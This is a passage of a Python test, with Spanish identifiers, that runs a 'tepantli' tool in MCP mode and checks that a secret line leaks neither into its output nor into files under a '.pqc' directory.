    r = subprocess.run([sys.executable, "-m", "tepantli", "mcp", "--raiz", str(proy)], env=env, cwd=proy,
                       input="".join(json.dumps(m) + "\n" for m in mensajes).encode(), capture_output=True, timeout=60)
    assert SECRETO_LINEA.encode() not in r.stdout
    assert [f for f in (proy / ".pqc").rglob("*") if f.is_file() and SECRETO_LINEA.encode() in f.read_bytes()] == []
    assert (proy / ".pqc" / ".gitignore").is_file()
